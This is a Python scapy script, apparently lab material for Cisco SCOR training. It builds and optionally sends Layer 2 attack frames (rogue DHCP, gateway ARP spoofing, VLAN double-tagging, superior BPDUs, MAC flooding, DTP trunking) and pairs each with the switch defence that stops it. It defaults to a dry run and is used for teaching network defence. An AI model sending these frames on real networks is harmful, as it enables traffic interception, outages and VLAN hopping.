#!/usr/bin/env python3
"""Layer 2 attack generator for the isolated SCOR lab (scapy). LAB USE ONLY.

Every attack targets the lab switch ASW1 and the users VLAN 10 (10.0.10.0/24). By default the script only BUILDS
the frames and prints them (dry run). It sends them only with --send --iface IFACE --i-own-this-lab.
Running these attacks on a network you do not own or are not authorised to test is illegal.

  rogue-dhcp   DHCP OFFER from a fake server            -> stopped by DHCP snooping (untrusted port)
  arp-spoof    gratuitous ARP claiming the gateway IP   -> stopped by Dynamic ARP Inspection
  double-tag   802.1Q-in-802.1Q frame to VLAN 99        -> fails when the native VLAN is unused (999) and not on access ports
  bpdu         superior RSTP BPDU (priority 0)          -> port err-disabled by BPDU guard / blocked by root guard
  mac-flood    frames from many random source MACs      -> limited by port security (maximum 2)
  dtp          DTP "desirable" frame to form a trunk    -> ignored with 'switchport nonegotiate' + mode access
"""
from __future__ import annotations

import argparse
import sys

from scapy.all import (ARP, BOOTP, DHCP, IP, LLC, SNAP, STP, UDP, Dot1Q, Dot3, Ether, Raw, RandMAC,  # noqa: F401
                       conf, sendp)

GW_IP, GW_MAC_FAKE = "10.0.10.1", "02:00:00:66:66:66"
VICTIM = "10.0.10.100"


def frames(kind: str, count: int) -> list:
    if kind == "rogue-dhcp":
        return [Ether(src=GW_MAC_FAKE, dst="ff:ff:ff:ff:ff:ff") / IP(src="10.0.10.66", dst="255.255.255.255")
                / UDP(sport=67, dport=68) / BOOTP(op=2, yiaddr=VICTIM, siaddr="10.0.10.66", xid=0x1234)
                / DHCP(options=[("message-type", "offer"), ("server_id", "10.0.10.66"), ("router", "10.0.10.66"),
                                ("name_server", "10.0.10.66"), ("lease_time", 3600), "end"])]
    if kind == "arp-spoof":
        return [Ether(src=GW_MAC_FAKE, dst="ff:ff:ff:ff:ff:ff")
                / ARP(op=2, hwsrc=GW_MAC_FAKE, psrc=GW_IP, hwdst="ff:ff:ff:ff:ff:ff", pdst=GW_IP)]
    if kind == "double-tag":
        # outer tag = attacker's access VLAN assumed to equal the trunk native VLAN (the misconfiguration), inner = target
        return [Ether(src=GW_MAC_FAKE, dst="ff:ff:ff:ff:ff:ff") / Dot1Q(vlan=10) / Dot1Q(vlan=99)
                / IP(src="10.0.10.66", dst="10.0.99.12") / UDP(sport=40000, dport=9) / Raw(b"lab-vlan-hop")]
    if kind == "bpdu":
        return [Dot3(src=GW_MAC_FAKE, dst="01:80:c2:00:00:00") / LLC(dsap=0x42, ssap=0x42, ctrl=3)
                / STP(version=2, bpdutype=2, bpduflags=0x3c, rootid=0, rootmac=GW_MAC_FAKE, pathcost=0,
                      bridgeid=0, bridgemac=GW_MAC_FAKE, portid=0x8001)]
    if kind == "mac-flood":
        return [Ether(src=RandMAC(), dst=RandMAC()) / IP(src="10.0.10.66", dst="10.0.10.200") / UDP(sport=40000, dport=9)
                for _ in range(count)]
    if kind == "dtp":
        # DTP: SNAP OUI 00000c, PID 0x2004; TLVs domain(1), status(2)=desirable 0x03, type(3)=802.1Q 0xa5
        payload = bytes.fromhex("01" "0001" "000d" + "00" * 9 + "0002" "0005" "03" "0003" "0005" "a5")
        return [Dot3(src=GW_MAC_FAKE, dst="01:00:0c:cc:cc:cc") / LLC(dsap=0xaa, ssap=0xaa, ctrl=3)
                / SNAP(OUI=0x0c, code=0x2004) / Raw(payload)]
    raise SystemExit(f"unknown attack {kind}")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("attack", choices=["rogue-dhcp", "arp-spoof", "double-tag", "bpdu", "mac-flood", "dtp"])
    ap.add_argument("--count", type=int, default=5)
    ap.add_argument("--send", action="store_true")
    ap.add_argument("--iface")
    ap.add_argument("--i-own-this-lab", action="store_true", help="confirm the target network is your isolated lab")
    a = ap.parse_args()
    pkts = frames(a.attack, a.count)
    for p in pkts[:3]:
        print(p.summary())
    if len(pkts) > 3:
        print(f"... {len(pkts)} frames in total")
    if not a.send:
        print("dry run - nothing sent (use --send --iface IFACE --i-own-this-lab in your isolated lab)")
        return 0
    if not (a.iface and a.i_own_this_lab):
        sys.exit("refusing to send: --iface and --i-own-this-lab are required")
    conf.verb = 0
    sendp(pkts, iface=a.iface, inter=0.1)
    print(f"sent {len(pkts)} frame(s) on {a.iface}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
